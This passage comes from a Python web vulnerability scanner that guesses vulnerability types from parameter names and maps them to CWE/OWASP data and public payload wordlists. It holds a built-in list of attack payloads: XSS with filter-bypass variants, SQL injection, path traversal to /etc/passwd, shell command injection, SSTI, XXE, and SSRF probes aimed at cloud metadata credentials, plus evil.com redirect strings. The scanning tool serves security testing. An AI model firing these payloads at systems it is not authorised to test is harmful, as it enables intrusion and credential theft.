                'priority': 4
            })

        # ===== STEP 8.1: SSRF (Server-Side Request Forgery) =====
        if self._matches_pattern(param_name, 'ssrf'):
            matched_any_pattern = True
            # SSRF in URL params è più pericoloso
            is_url_like = any(p in param_name_lower for p in ['url', 'uri', 'href', 'src', 'link', 'endpoint'])
            confidence = 70 if is_url_like else 55

            vulnerabilities.append({
                'type': 'ssrf',
                'confidence': confidence,
                'context': 'url_fetch_parameter' if is_url_like else 'potential_ssrf_vector',
                'evidence': f'Parameter name matches SSRF pattern: {param_name}',
                'priority': 2 if is_url_like else 3
            })

        # ===== STEP 8.2: NoSQL Injection =====
        if self._matches_pattern(param_name, 'nosqli'):
            matched_any_pattern = True
            # JSON-like value or MongoDB-style ID boost confidence
            is_nosql_hint = (
                param_value_str.startswith(('{', '[', '$'))
                or param_name_lower in ('_id', 'objectid', 'oid')
            )
            confidence = 65 if is_nosql_hint else 45

            vulnerabilities.append({
                'type': 'nosqli',
                'confidence': confidence,
                'context': 'nosql_parameter' if is_nosql_hint else 'potential_nosql_vector',
                'evidence': f'Parameter name matches NoSQL injection pattern: {param_name}',
                'priority': 3
            })

        # ===== STEP 8.5: CRLF Injection =====
        if self._matches_pattern(param_name, 'crlf'):
            matched_any_pattern = True
            # CRLF in URL params è più pericoloso (HTTP Response Splitting)
            is_url_param = any(p in param_name.lower() for p in ['url', 'redirect', 'location', 'goto'])
            confidence = 65 if is_url_param else 50

            vulnerabilities.append({
                'type': 'crlf',
                'confidence': confidence,
                'context': 'header_injection_vector' if is_url_param else 'potential_header_injection',
                'evidence': f'Parameter name matches CRLF injection pattern: {param_name}',
                'priority': 2 if is_url_param else 3
            })

        # ===== STEP 8.6: XPath Injection =====
        if self._matches_pattern(param_name, 'xpath'):
            matched_any_pattern = True
            # XPath in auth context è più critico
            is_auth_param = any(p in param_name.lower() for p in ['user', 'login', 'password', 'auth'])
            confidence = 60 if is_auth_param else 45

            vulnerabilities.append({
                'type': 'xpath',
                'confidence': confidence,
                'context': 'xml_authentication' if is_auth_param else 'xml_query',
                'evidence': f'Parameter name matches XPath injection pattern: {param_name}',
                'priority': 2 if is_auth_param else 3
            })

        # ===== STEP 9: CSRF (Cross-Site Request Forgery) =====
        # Rileva parametri che potrebbero essere vulnerabili a CSRF
        # Criteri: parametro senza CSRF token + azione state-changing
        if self._matches_pattern(param_name, 'csrf_action'):
            matched_any_pattern = True
            # Confidence dipende dal tipo di azione
            is_high_risk = any(p in param_name.lower() for p in ['password', 'delete', 'transfer', 'payment'])
            confidence = 70 if is_high_risk else 50

            vulnerabilities.append({
                'type': 'csrf',
                'confidence': confidence,
                'context': 'state_changing_action',
                'evidence': f'State-changing parameter without apparent CSRF protection: {param_name}',
                'priority': 2 if is_high_risk else 3
            })

        # ===== STEP 10: FALLBACK per parametri sconosciuti =====
        # Se nessun pattern ha matchato, testa comunque XSS con bassa confidenza
        # SQLi fallback SOLO se il nome parametro suggerisce uso database
        if not matched_any_pattern:
            # Check se il nome suggerisce reflection (XSS-prone)
            is_reflection_prone = self._matches_pattern(param_name, 'xss_reflection')
            is_xss_compound = self._matches_pattern(param_name, 'xss_compound')

            if is_reflection_prone or is_xss_compound:
                # Parametro che tipicamente riflette input → XSS con confidence media
                confidence = 55 if is_reflection_prone else 48  # Compound leggermente più basso
                vulnerabilities.append({
                    'type': 'xss',
                    'confidence': confidence,
                    'context': 'reflection_prone_parameter',
                    'evidence': f'Reflection-prone parameter name: {param_name}',
                    'priority': 2
                })
                matched_any_pattern = True
            else:
                # Parametro generico → XSS con bassa confidence
                vulnerabilities.append({
                    'type': 'xss',
                    'confidence': 40,
                    'context': 'unknown_parameter',
                    'evidence': f'Unknown parameter tested for XSS: {param_name}',
                    'priority': 3
                })

            # SQLi fallback - SOLO per parametri che sembrano database-related
            # Evita falsi positivi su parametri testuali come 'name', 'message', etc.
            sqli_hint_patterns = [
                r'.*id$', r'.*_id$', r'.*num.*', r'.*count.*', r'.*index.*',
                r'.*key.*', r'.*code.*', r'.*no$', r'.*number.*', r'.*pk.*',
                r'.*ref.*', r'.*row.*', r'.*seq.*', r'.*val.*', r'.*value.*'
            ]
            is_db_likely = any(re.match(p, param_name_lower) for p in sqli_hint_patterns)

            # Anche numeri nel valore suggeriscono uso database
            if param_value_str and param_value_str.isdigit():
                is_db_likely = True

            if is_db_likely:
                vulnerabilities.append({
                    'type': 'sqli',
                    'confidence': 30,  # Ridotta da 35
                    'context': 'unknown_parameter_db_hint',
                    'evidence': f'Unknown parameter with DB hints tested for SQLi: {param_name}',
                    'priority': 4
                })

        # Ordina per priorità (1 = massima)
        vulnerabilities.sort(key=lambda x: (x.get('priority', 5), -x.get('confidence', 0)))

        # Enrich con dati taxonomy (CWE, OWASP, severity)
        vulnerabilities = self._enrich_with_taxonomy(vulnerabilities)

        return vulnerabilities

    def analyze_parameter_context(self, param_name: str, all_param_names: list) -> dict:
        """
        Analizza il contesto del parametro basandosi sugli altri parametri presenti.

        Esempi:
        - Se vedi ['user', 'password'] insieme → authentication context → SQLi più probabile
        - Se vedi ['file', 'upload', 'type'] → file upload context → LFI possibile
        - Se vedi ['search', 'query', 'page'] → search context → XSS reflection probabile

        Returns:
            {
                'context': 'authentication' | 'search' | 'file_operation' | 'generic',
                'confidence_boost': int (0-20, da aggiungere alla confidence base)
            }
        """
        normalized_names = [ParameterNormalizer.normalize(p) for p in all_param_names]

        # Authentication context
        auth_indicators = ['user', 'username', 'password', 'pass', 'login', 'email']
        auth_count = sum(1 for ind in auth_indicators if any(ind in n for n in normalized_names))

        if auth_count >= 2:
            return {
                'context': 'authentication',
                'confidence_boost': 15,
                'reason': 'Multiple auth parameters detected'
            }

        # Search context
        search_indicators = ['search', 'query', 'keyword', 'q', 'find', 'term']
        search_count = sum(1 for ind in search_indicators if any(ind in n for n in normalized_names))

        if search_count >= 1:
            return {
                'context': 'search',
                'confidence_boost': 10,
                'reason': 'Search parameters detected'
            }

        # File operation context
        file_indicators = ['file', 'upload', 'download', 'path', 'filename', 'attach']
        file_count = sum(1 for ind in file_indicators if any(ind in n for n in normalized_names))

        if file_count >= 2:
            return {
                'context': 'file_operation',
                'confidence_boost': 12,
                'reason': 'File operation parameters detected'
            }

        # Database context
        db_indicators = ['id', 'table', 'column', 'where', 'sort', 'order', 'limit']
        db_count = sum(1 for ind in db_indicators if any(ind in n for n in normalized_names))

        if db_count >= 2:
            return {
                'context': 'database_query',
                'confidence_boost': 10,
                'reason': 'Database query parameters detected'
            }

        return {
            'context': 'generic',
            'confidence_boost': 0,
            'reason': 'No specific context detected'
        }

    def _enrich_with_taxonomy(self, vulnerabilities: List[Dict]) -> List[Dict]:
        """
        Enrich vulnerability data with taxonomy information.

        Adds CWE IDs, OWASP categories, and severity scores from TaxonomyDatabase.
        """
        if not TAXONOMY_AVAILABLE:
            return vulnerabilities

        try:
            for vuln in vulnerabilities:
                vuln_type = vuln.get('type', '').lower()

                # Get CWE mapping
                for cwe_id, (mapped_type, name) in TaxonomyDatabase.CWE_MAPPING.items():
                    if vuln_type == mapped_type or vuln_type in mapped_type:
                        vuln['cwe_id'] = cwe_id
                        vuln['cwe_name'] = name
                        break

                # Get OWASP category
                for owasp_id, vuln_types in TaxonomyDatabase.OWASP_MAPPING.items():
                    if vuln_type in vuln_types or any(vuln_type in vt for vt in vuln_types):
                        vuln['owasp_category'] = owasp_id
                        break

                # Get severity score
                if vuln_type in TaxonomyDatabase.SEVERITY_SCORES:
                    vuln['cvss_base'] = TaxonomyDatabase.SEVERITY_SCORES[vuln_type]
                elif 'cvss_base' not in vuln:
                    vuln['cvss_base'] = 5.0  # Default medium

        except Exception as e:
            logger.debug(f"Taxonomy enrichment failed: {e}")

        return vulnerabilities

    def _get_reflection_context(self, value, html):
        """Determine the context where a value is reflected"""
        # Create patterns to check different contexts
        contexts = {
            'html': rf'>[^<]*{re.escape(value)}[^>]*<',
            'attribute': rf'=["\']?[^"\']*{re.escape(value)}[^"\']*["\']?[\s>]',
            'javascript': rf'<script[^>]*>[^<]*{re.escape(value)}[^<]*</script>',
            'css': rf'<style[^>]*>[^<]*{re.escape(value)}[^<]*</style>',
            'comment': rf'<!--[^>]*{re.escape(value)}[^>]*-->'
        }
        
        for context, pattern in contexts.items():
            if re.search(pattern, html, re.I | re.S):
                return context
        
        return None


class WordlistMapper:
    """Map vulnerabilities to appropriate wordlists"""

    # Third-party wordlists ship LFI/path-traversal and open-redirect
    # placeholder tokens that never get resolved at runtime; mirror the
    # same table SmartCrawler uses (:data:`SmartCrawler._WORDLIST_PLACEHOLDERS`)
    # so load_payloads_from_files can substitute them without crossing
    # class boundaries. Also mirrored in extensions/payload_manager.py.
    _WORDLIST_PLACEHOLDERS = {
        '{FILE}': 'etc/passwd',
        '{PATH}': 'etc/passwd',
        '{FILENAME}': 'passwd',
        '{target}': 'orcanary.example',
        '{TARGET}': 'orcanary.example',
        'example.com': 'orcanary.example',
        'google.com': 'orcanary.example',
    }

    @classmethod
    def _substitute_wordlist_placeholders(cls, line):
        """Resolve known placeholder tokens inside a wordlist line."""
        for token, replacement in cls._WORDLIST_PLACEHOLDERS.items():
            if token in line:
                line = line.replace(token, replacement)
        return line

    # ========== INTERNAL FALLBACK PAYLOADS ==========
    # Usati quando i wordlist esterni non sono disponibili
    INTERNAL_PAYLOADS = {
        'xss': [
            # Payload semplici ed efficaci per XSS
            '<script>alert(1)</script>',
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert(1)>',
            '<svg onload=alert(1)>',
            '<body onload=alert(1)>',
            '"><script>alert(1)</script>',
            "'-alert(1)-'",
            '<img src=x onerror="alert(1)">',
            '<ScRiPt>alert(1)</sCrIpT>',
            '<IMG SRC="javascript:alert(1);">',
            '<a href="javascript:alert(1)">click</a>',
            # Anchor tag mutation points (WAF bypass variants)
            '<A HREF="javascript:alert(1)">x</A>',
            '<a href="JaVaScRiPt:alert(1)">x</a>',
            '<a href="java\tscript:alert(1)">x</a>',
            '<a href="java\nscript:alert(1)">x</a>',
            '<a href="&#106;avascript:alert(1)">x</a>',
            "<a href='javascript:alert(1)'>x</a>",
            '<a href=javascript:alert(1)>x</a>',
            '<a onclick="alert(1)">x</a>',
            '<a onmouseover="alert(1)">x</a>',
            '"><img src=x onerror=alert(1)>',
            "' onfocus=alert(1) autofocus='",
            '<input onfocus=alert(1) autofocus>',
            '<marquee onstart=alert(1)>',
            '<video><source onerror=alert(1)>',
            '<audio src=x onerror=alert(1)>',
            '<details open ontoggle=alert(1)>',
            '{{constructor.constructor("alert(1)")()}}',  # Angular
            '${alert(1)}',  # Template literal
        ],
        'sqli': [
            # SQL Injection payloads
            "' OR '1'='1",
            "' OR 1=1--",
            "' OR 1=1#",
            "1' OR '1'='1",
            "admin'--",
            "1 OR 1=1",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "1' AND '1'='1",
            "1' AND SLEEP(5)--",
            "'; WAITFOR DELAY '0:0:5'--",
            "1' ORDER BY 1--",
            "1' ORDER BY 10--",
            "-1 UNION SELECT 1,2,3--",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
        ],
        'lfi': [
            # LFI payloads
            '../../../etc/passwd',
            '../../../../etc/passwd',
            '../../../../../etc/passwd',
            '....//....//....//etc/passwd',
            '/etc/passwd',
            '..\\..\\..\\..\\windows\\win.ini',
            '/proc/self/environ',
            '....//....//....//windows/win.ini',
            'file:///etc/passwd',
            'php://filter/convert.base64-encode/resource=/etc/passwd',
            'php://input',
            '/var/log/apache2/access.log',
            '/var/log/nginx/access.log',
        ],
        'rce': [
            # RCE payloads - echo markers first (strongest causal evidence)
            '; echo XRCE$(expr 31337 + 7919)XRCE',
            '| echo XRCE$(expr 31337 + 7919)XRCE',
            '`echo XRCE$(expr 31337 + 7919)XRCE`',
            '$(echo XRCE$(expr 31337 + 7919)XRCE)',
            # Classic command output detection
            '; id',
            '| id',
            '`id`',
            '$(id)',
            '; whoami',
            '| whoami',
            '& whoami',
            '; cat /etc/passwd',
            '| cat /etc/passwd',
            # Time-based detection
            '; sleep 5',
            '| sleep 5',
            # Windows
            '& dir',
            '| type c:\\windows\\win.ini',
        ],
        'ssti': [
            # SSTI payloads - unique expressions first (avoid false positives with common numbers)
            '{{49163*49163}}',     # = 2417000569 (unique, never appears naturally)
            '${49163*49163}',      # FreeMarker/EL variant
            '<%= 49163*49163 %>',  # ERB variant
            '#{49163*49163}',      # Ruby/EL variant
            # Classic expressions (used as secondary confirmation)
            '{{7*7}}',
            '${7*7}',
            '#{7*7}',
            '<%= 7*7 %>',
            # Context leaks
            '{{config}}',
            '{{self}}',
            '{{"".__class__}}',
            "${T(java.lang.Runtime).getRuntime().exec('id')}",
            "{{_self.env.registerUndefinedFilterCallback('exec')}}",
            '{{request}}',
            '${request}',
        ],
        'xxe': [
            # XXE payloads
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
        ],
        'ldapi': [
            # LDAP Injection
            '*',
            '*)(&',
            '*)(uid=*))(|(uid=*',
            'admin*',
            '*)(objectClass=*',
        ],
        'open_redirect': [
            # Open Redirect
            '//evil.com',
            'https://evil.com',
            '//evil.com/%2f..',
            '/\\evil.com',
            '////evil.com',
        ],
        'crlf': [
            '%0d%0aSet-Cookie:crlf=injected',
            '%0ASet-Cookie:test=crlf',
            '\\r\\nSet-Cookie:crlf=injected',
            '%0d%0aLocation:http://evil.com',
        ],
        'xpath': [
            "' or '1'='1",
            "' or 1=1 or ''='",
            "test'",
            "' | //user/password | '",
        ],
        'ssrf': [
            # SSRF payloads - internal service probing
            'http://127.0.0.1/',
            'http://localhost/',
            'http://[::1]/',
            'http://0.0.0.0/',
            'http://127.1/',
            # Cloud metadata endpoints
            'http://169.254.169.254/latest/meta-data/',
            'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
            'http://metadata.google.internal/computeMetadata/v1/',
            # Alternative protocols
            'file:///etc/passwd',
            'gopher://127.0.0.1:25/',
            'dict://127.0.0.1:11211/',
            # Bypass techniques
            'http://2130706433/',  # Decimal 127.0.0.1
            'http://0x7f000001/',  # Hex 127.0.0.1
            'http://017700000001/',  # Octal 127.0.0.1
        ],
        'nosqli': [
            # NoSQL Injection payloads - MongoDB operators
            '{"$gt":""}',
            '{"$ne":""}',
            '{"$regex":".*"}',
            '{"$exists":true}',
            "' || '1'=='1",
            '[$ne]=1',
            '[$gt]=',
            '[$regex]=.*',
            # Authentication bypass
            '{"username":{"$ne":""},"password":{"$ne":""}}',
            "true, $where: '1 == 1'",
            "'; return true; var x='",
        ],
    }

    def __init__(self, base_paths=None):
        self.base_paths = base_paths or {
            'fuzzdb': '/usr/share/wordlists/fuzzdb',
            'payloads': '/usr/share/wordlists/PayloadsAllTheThings',
            'seclists': '/usr/share/wordlists/SecLists'
        }

        # Intelligent recursive scanning
        self.use_intelligent_scan = True  # Feature flag
        self.intelligent_cache = {}  # Cache per file trovati

        # Vulnerability keywords per intelligent matching
        self.vuln_keywords = {
            # Keywords are substring-matched against wordlist dir/file names, so
            # generic shared terms cross-contaminate: 'injection' pulled SQLi
            # files into SSTI selection (and vice versa), 'html'/'script' pulled
            # unrelated files into XSS. Keep only vuln-specific keywords.
            'sqli': ['sql', 'sqli', 'database', 'mysql', 'mssql', 'postgres', 'oracle', 'sqlite'],
            'xss': ['xss', 'cross-site', 'javascript'],
            'lfi': ['lfi', 'file-inclusion', 'path-traversal', 'directory-traversal', 'traversal'],
            'rfi': ['rfi', 'remote-file', 'remote-inclusion'],
            'rce': ['rce', 'command', 'cmd', 'exec', 'shell', 'code-execution', 'os-command'],
            'xxe': ['xxe', 'xml', 'external-entity'],
            'ssti': ['ssti', 'template', 'jinja', 'twig', 'velocity'],
            'csrf': ['csrf', 'cross-site-request'],
            'crlf': ['crlf', 'http-response-splitting', 'header-injection'],
            'xpath': ['xpath', 'xml-injection'],
            'ldapi': ['ldap', 'ldapi', 'ldap-injection'],
            'open_redirect': ['redirect', 'open-redirect', 'url-redirect'],
            'file_upload': ['upload', 'file-upload', 'extension'],
            'idor': ['idor', 'insecure-direct-object'],
            'nosqli': ['nosql', 'mongodb', 'couchdb', 'cassandra'],
            'ssrf': ['ssrf', 'server-side-request', 'request-forgery', 'url-fetch'],
        }

        # Technology keywords
        self.tech_keywords = {
            'mysql': ['mysql', 'mariadb'],
            'mssql': ['mssql', 'sqlserver', 'tsql'],
            'postgresql': ['postgres', 'postgresql', 'pgsql'],
            'oracle': ['oracle', 'plsql'],
            'sqlite': ['sqlite'],
            'php': ['php'],
            'java': ['java', 'jsp', 'spring'],
            'python': ['python', 'django', 'flask'],
            'nodejs': ['node', 'nodejs', 'javascript', 'express'],
            'asp': ['asp', 'aspx', 'dotnet'],
            'ruby': ['ruby', 'rails'],
        }

        self.wordlist_map = {
            'xss': {
                'fuzzdb': [
                    'attack/xss/xss-rsnake.txt',
                    'attack/xss/xss-other.txt',
                    'attack/xss/XSSPolyglot.txt'
                ],
                'payloads': [
                    'XSS Injection/Intruders/JHADDIX_XSS.txt',
                    'XSS Injection/Intruders/XSS_Polyglots.txt',
                    'XSS Injection/Intruders/BRUTELOGIC-XSS-STRINGS.txt'
                ],
                'seclists': [
                    'Fuzzing/XSS/XSS-BruteLogic.txt',
                    'Fuzzing/XSS/XSS-Jhaddix.txt',
                    'Fuzzing/Polyglots/XSS-Polyglots.txt'
                ]
            },
            'sqli': {
                'fuzzdb': [
                    'attack/sql-injection/detect/Generic_SQLI.txt',
                    'attack/sql-injection/detect/MySQL.txt',
                    'attack/sql-injection/detect/MSSQL.txt'
                ],
                'payloads': [
                    'SQL Injection/Intruder/Generic_Fuzz.txt',
                    'SQL Injection/Intruder/SQLi_Polyglots.txt',
                    'SQL Injection/Intruder/Auth_Bypass.txt'
                ],
                'seclists': [
                    'Fuzzing/SQLi/Generic-SQLi.txt',
                    'Fuzzing/SQLi/quick-SQLi.txt',
                    'Fuzzing/Databases/MySQL.fuzzdb.txt'
                ]
            },
            'lfi': {
                'fuzzdb': [
                    'attack/lfi/JHADDIX_LFI.txt',
                    'attack/path-traversal/traversals-8-deep-exotic-encoding.txt'
                ],
                'payloads': [
                    'File Inclusion/Intruders/JHADDIX_LFI.txt',
                    'File Inclusion/Intruders/LFI-WindowsFileCheck.txt',
                    'Directory Traversal/Intruder/directory_traversal.txt'
                ],
                'seclists': [
                    'Fuzzing/LFI/LFI-Jhaddix.txt',
                    'Fuzzing/LFI/LFI-gracefulsecurity-linux.txt',
                    'Fuzzing/LFI/LFI-gracefulsecurity-windows.txt'
                ]
            },
            'rce': {
                'fuzzdb': [
                    'attack/os-cmd-execution/command-execution-unix.txt',
                    'attack/os-cmd-execution/Commands-Windows.txt'
                ],
                'payloads': [
                    'Command Injection/Intruder/command_exec.txt',
                    'Command Injection/README.md'
                ],
                'seclists': [
                    'Fuzzing/command-injection-commix.txt'
                ]
            },
            'xxe': {
                'fuzzdb': [
                    'attack/xml/xml-attacks.txt'
                ],
                'payloads': [
                    'XXE Injection/Files/Classic XXE.xml',
                    'XXE Injection/Intruders/XXE_Fuzzing.txt'
                ],
                'seclists': [
                    'Fuzzing/XXE-Fuzzing.txt'
                ]
            },
            'ssti': {
                'payloads': [
                    'Server Side Template Injection/Intruder/ssti.fuzz'
                ],
                'seclists': [
                    'Fuzzing/template-engines-special-vars.txt',
                    'Fuzzing/template-engines-expression.txt'
                ]
            },
            'file_upload': {
                'fuzzdb': [
                    'attack/file-upload/alt-extensions-php.txt',
                    'attack/file-upload/file-ul-filter-bypass-x-platform-php.txt'
                ],
                'payloads': [
                    'Upload Insecure Files/Extension PHP/',
                    'Upload Insecure Files/Picture Metadata/'
                ]
            },
            'open_redirect': {
                'payloads': [
                    'Open Redirect/Intruder/Open-Redirect-payloads.txt'
                ]
            },
            'ldapi': {
                'fuzzdb': [
                    'attack/ldap/ldap-injection.txt'
                ],
                'payloads': [
                    'LDAP Injection/Intruder/LDAP_FUZZ.txt'
                ],
                'seclists': [
                    'Fuzzing/LDAP.Fuzzing.txt'
                ]
            },
            # Extended vulnerability types
            'idor': {
                'seclists': [
                    'Fuzzing/ID-References.txt'
                ]
            },
            'path_traversal': {
                'fuzzdb': [
                    'attack/path-traversal/traversals-8-deep-exotic-encoding.txt'
                ],
                'seclists': [
                    'Fuzzing/LFI/LFI-gracefulsecurity-linux.txt'
                ]
            },
            'auth_bypass': {
                'seclists': [
                    'Fuzzing/Auth-Bypass.txt'
                ],
                'payloads': [
                    'SQL Injection/Intruder/Auth_Bypass.txt'
                ]
            },
            'css_injection': {
                'payloads': [
                    'XSS Injection/Intruders/CSS-Injection.txt'
                ]
            },
            'nosqli': {
                'fuzzdb': [
                    'attack/no-sql-injection/mongodb.txt'
                ],
                'payloads': [
                    'NoSQL Injection/Intruder/MongoDB.txt',
                    'NoSQL Injection/Intruder/NoSQL.txt'
                ],
                'seclists': [
                    'Fuzzing/Databases/NoSQL.txt'
                ]
            },
            'crlf': {
                'fuzzdb': [
                    'attack/http-protocol/crlf-injection.txt'
                ],
                'payloads': [
                    'CRLF Injection/Files/crlfinjection.txt'
                ]
            },
            'cors': {
                'payloads': [
                    'CORS Misconfiguration/README.md'
                ]
            },
            'csv_injection': {
                'payloads': [
                    'CSV Injection/README.md'
                ]
            },
            'deserialization': {
                'payloads': [
                    'Insecure Deserialization/Files/',
                    'Insecure Deserialization/PHP.md',
                    'Insecure Deserialization/Java.md',
                    'Insecure Deserialization/Python.md'
                ]
            },
            'graphql': {
                'payloads': [
                    'GraphQL Injection/README.md'
                ]
            },
            'smuggling': {
                'payloads': [
                    'Request Smuggling/README.md'
                ]
            },
            'race_condition': {
                'payloads': [
                    'Race Condition/README.md'
                ]
            },
            'saml': {
                'payloads': [
                    'SAML Injection/README.md'
                ]
            },
            'ssi': {
                'fuzzdb': [
                    'attack/server-side-include/server-side-includes-generic.txt'
                ],
                'payloads': [
                    'Server Side Include Injection/Files/ssi_esi.txt'
                ],
                'seclists': [
                    'Fuzzing/SSI-Injection-Jhaddix.txt'
                ]
            },
            'xpath': {
                'fuzzdb': [
                    'attack/xpath/xpath-injection.txt'
                ],
                'payloads': [
                    'XPATH Injection/README.md'
                ]
            },
            'xslt': {
                'payloads': [
                    'XSLT Injection/Files/'
                ]
            },
            'cache_deception': {
                'payloads': [
                    'Web Cache Deception/README.md'
                ]
            },
            'websocket': {
                'payloads': [
                    'Web Sockets/Files/ws-harness.py'
                ]
            },
            'jwt': {
                'payloads': [
                    'JSON Web Token/README.md'
                ]
            },
            'prototype_pollution': {
                'payloads': [
                    'Prototype Pollution/README.md'
                ]
            },
            'dom_clobbering': {
                'payloads': [
                    'DOM Clobbering/README.md'
                ]
            },
            'mass_assignment': {
                'payloads': [
                    'Mass Assignment/README.md'
                ]
            },
            'type_juggling': {
                'payloads': [
                    'Type Juggling/README.md'
                ]
            },
            'latex': {
                'payloads': [
                    'LaTeX Injection/README.md'
                ]
            },
            'oauth': {
                'payloads': [
                    'OAuth Misconfiguration/README.md'
                ]
            },
            'orm': {
                'payloads': [
                    'ORM Leak/README.md'
                ]
            },
            'prompt_injection': {
                'payloads': [
                    'Prompt Injection/README.md'
                ]
            },
            'regex': {
                'payloads': [
                    'Regular Expression/README.md'
                ]
            },
            'hpp': {
                'fuzzdb': [
                    'attack/http-protocol/hpp.txt'
                ],
                'payloads': [
                    'HTTP Parameter Pollution/README.md'
                ]
            },
            'tabnabbing': {
                'payloads': [
                    'Tabnabbing/README.md'
                ]
            },
            'zip_slip': {
                'payloads': [
                    'Zip Slip/README.md'
                ]
            },
            'unicode': {
                'fuzzdb': [
                    'attack/unicode/'
                ],
                'seclists': [
                    'Fuzzing/Unicode.txt'
                ]
            },
            'format_string': {
                'fuzzdb': [
                    'attack/format-strings/format-strings.txt'
                ],
                'seclists': [
                    'Fuzzing/FormatString-Jhaddix.txt'
                ]
            },
            'integer_overflow': {
                'fuzzdb': [
                    'attack/integer-overflow/integer-overflows.txt'
                ]
            },
            'control_chars': {
                'fuzzdb': [
                    'attack/control-chars/'
                ],
                'seclists': [
                    'Fuzzing/special-chars.txt'
                ]
            },
            'business_logic': {
                'fuzzdb': [
                    'attack/business-logic/'
                ],
                'payloads': [
                    'Business Logic Errors/README.md'
                ]
            },
            'json': {
                'fuzzdb': [
                    'attack/json/JSON_Fuzzing.txt'
                ],
                'seclists': [
                    'Fuzzing/JSON.Fuzzing.txt'
                ]
            },
            'polyglot': {
                'seclists': [
                    'Fuzzing/Polyglots/SQLi-Polyglots.txt',
                    'Fuzzing/Polyglots/XSS-Polyglots.txt',
                    'Fuzzing/Polyglots/XSS-Polyglot-Ultimate-0xsobky.txt'
                ]
            },
            'dos': {
                'payloads': [
                    'Denial of Service/README.md'
                ]
            },
            'dns': {
                'payloads': [
                    'DNS Rebinding/README.md'
                ]
            },
            'hidden_params': {
                'payloads': [
                    'Hidden Parameters/README.md'
                ]
            },
            'iosec': {
                'payloads': [
                    'Insecure Direct Object References/README.md'
                ]
            }
        }
    
    # One-shot detectors whose detectors are entirely self-contained
    # (fixed payloads / dynamic markers / response-header checks) — they
    # do not consume wordlist-driven payloads, and asking for wordlists
    # for them wastes IO and surfaces "No payloads available" warnings
    # on paths that correctly ran the dedicated probe. Mirrors the
    # TESTABLE_VULN_TYPES entries whose dispatch lives outside the
    # per-vuln-type legacy loop.
    _ONESHOT_TYPES_NO_WORDLIST = frozenset({
        'cors', 'prototype_pollution', 'mass_assignment',
        'hpp', 'graphql', 'jwt', 'race', 'idor', 'file_upload',
    })

    def get_wordlists_for_vulnerability(self, vuln_type, technology=None):
        """
        Get appropriate wordlists for a vulnerability type.

        ENHANCED: Usa intelligent scanning se abilitato (use_intelligent_scan=True),
        altrimenti fallback al mapping statico (backward compatible).

        Returns ``[]`` for one-shot detectors that carry their own payload
        logic (see :data:`_ONESHOT_TYPES_NO_WORDLIST`) — asking the mapper
        for a wordlist on these types is a category error.
        """
        if (vuln_type or '').lower() in self._ONESHOT_TYPES_NO_WORDLIST:
            return []
        wordlists = []

        # Intelligent scanning mode
        if self.use_intelligent_scan:
            intelligent_files = self._find_wordlist_files_intelligent(vuln_type, technology)

            if intelligent_files:
                for filepath in intelligent_files:
                    source = 'unknown'
                    for src_name, base_path in self.base_paths.items():
                        if filepath.startswith(base_path):
                            source = src_name
                            break

                    wordlists.append({
                        'source': source,
                        'path': filepath,
                        'relative_path': filepath.replace(self.base_paths.get(source, ''), '').lstrip('/')
                    })

                return wordlists

        # FALLBACK: Old static mapping (backward compatible)
        if vuln_type not in self.wordlist_map:
            return wordlists

        vuln_lists = self.wordlist_map[vuln_type]

        # Build full paths
        for source, paths in vuln_lists.items():
            if source in self.base_paths:
                for path in paths:
                    full_path = f"{self.base_paths[source]}/{path}"
                    wordlists.append({
                        'source': source,
                        'path': full_path,
                        'relative_path': path
                    })

        return wordlists

    def get_internal_payloads(self, vuln_type):
        """
        Get internal fallback payloads for a vulnerability type.
        Usato quando i wordlist esterni non sono disponibili.
        """
        vuln_type_lower = vuln_type.lower()
        return self.INTERNAL_PAYLOADS.get(vuln_type_lower, [])

    # ========== INTELLIGENT SCANNER METHODS ==========

    def _find_wordlist_files_intelligent(self, vuln_type, technology=None, max_depth=5):
        """
        Scansione ricorsiva intelligente delle wordlist directories.
        Trova TUTTI i file che matchano vulnerability + technology.

        Args:
            vuln_type: Tipo vulnerabilità
            technology: Stack tecnologico (opzionale)
            max_depth: Profondità massima ricerca

        Returns:
            Lista di path assoluti ai file wordlist
        """
        # Normalize technology: accept string, list, dict, or None
        if isinstance(technology, dict):
            # Extract tech names from dict (e.g. self.results['technologies'])
            tech_str = None
            for key in technology:
                val = str(key).lower() if key else ''
                if val:
                    tech_str = val
                    break
            technology = tech_str
        elif isinstance(technology, (list, set)):
            # Take first element if list
            technology = str(technology[0]).lower() if technology else None
        elif technology is not None:
            technology = str(technology).lower()

        cache_key = f"{vuln_type}_{technology}"
        if cache_key in self.intelligent_cache:
            return self.intelligent_cache[cache_key]

        found_files = []
        vuln_keywords = self.vuln_keywords.get(vuln_type, [vuln_type])
        tech_keywords = self.tech_keywords.get(technology, [technology]) if technology else []

        for source_name, base_dir in self.base_paths.items():
            if not os.path.exists(base_dir):
                continue

            for root, dirs, files in os.walk(base_dir):
                depth = root[len(base_dir):].count(os.sep)
                if depth > max_depth:
                    continue

                root_lower = root.lower()

                dir_matches_vuln = any(kw in root_lower for kw in vuln_keywords)

                if not dir_matches_vuln:
                    continue

                # Check if the directory itself is a vuln-specific directory
                # e.g. fuzzdb/attack/rfi/ - last component matches a keyword
                last_dir = os.path.basename(root).lower()
                dir_is_vuln_specific = any(kw == last_dir for kw in vuln_keywords)

                for filename in files:
                    if not self._is_wordlist_file(filename):
                        continue

                    filepath = os.path.join(root, filename)
                    filename_lower = filename.lower()

                    file_matches_vuln = any(kw in filename_lower for kw in vuln_keywords)

                    # If directory is vuln-specific (e.g. attack/rfi/), include all
                    # wordlist files in it even if filename doesn't repeat the keyword
                    matches_vuln = file_matches_vuln or dir_is_vuln_specific

                    file_matches_tech = True
                    if technology and tech_keywords:
                        file_matches_tech = any(kw in filename_lower or kw in root_lower for kw in tech_keywords)

                    if matches_vuln and file_matches_tech:
                        found_files.append(filepath)

        found_files = list(set(found_files))
        self.intelligent_cache[cache_key] = found_files

        return found_files

    def _is_wordlist_file(self, filename):
        """Check se il file è una wordlist valida"""
        # Issue #104: .md removed — PayloadsAllTheThings README.md files
        # contain TOC/links/narrative text that got loaded verbatim as "payloads"
